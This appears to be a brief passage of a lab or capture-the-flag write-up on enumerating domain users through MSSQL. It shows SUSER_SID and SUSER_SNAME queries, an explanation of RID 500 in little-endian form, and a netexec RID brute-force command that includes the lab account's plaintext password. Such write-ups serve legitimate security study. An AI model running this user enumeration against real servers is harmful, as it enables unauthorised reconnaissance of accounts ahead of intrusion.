#### MSSQL provides the mechanism to get information about domain users

```
SQL (scott  guest@master)> SELECT SUSER_SID('SIGNED\Administrator');
                                                              
-----------------------------------------------------------   
b'0105000000000005150000005b7bb0f398aa2245ad4a1ca4f4010000'  

SQL (scott  guest@master)> SELECT SUSER_SNAME(0x0105000000000005150000005b7bb0f398aa2245ad4a1ca4f4010000);
                     
--------------------   
SIGNED\Administrator

# RID is Relative Identifier.

- 500 in decimal = 0x000001F4 in hexadecimal.
- Little-endian means bytes are stored in reverse order.
- Therefore: 00 00 01 F4 becomes F4 01 00 00.
So:
0xf4010000 = RID 500 
```
```
# netexec RID bruteforce to dump all users.
$ netexec mssql 10.129.242.173 -u scott -p 'Sm230#C5NatH' --local-auth --rid-brute
```
